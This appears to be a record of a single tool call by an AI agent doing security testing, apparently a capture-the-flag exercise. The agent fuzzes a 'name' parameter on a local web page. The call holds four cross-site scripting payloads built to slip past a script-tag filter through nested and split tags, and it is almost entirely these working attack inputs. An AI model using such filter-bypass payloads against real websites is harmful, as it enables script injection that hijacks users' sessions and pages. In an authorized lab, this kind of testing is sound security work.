# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"keyword":"solution-text","max-requests":4,"url":"http://127.0.0.1:32810/page?name={{params(payload)}}","variables":{"payload":["\u003cscrscriptipt\u003ealert('XSS')\u003c/scrscriptipt\u003e","\u003cscrscript ipt\u003ealert('XSS')\u003c/scrscript ipt\u003e","\u003cscript \u003ealert('XSS')\u003c/script \u003e","\u003cscr\u003cscscript\u003eript\u003ealert('XSS')\u003c/scr\u003c/scscript\u003eript\u003e"]}},"identifier":"xss_bypass_batch"}
```

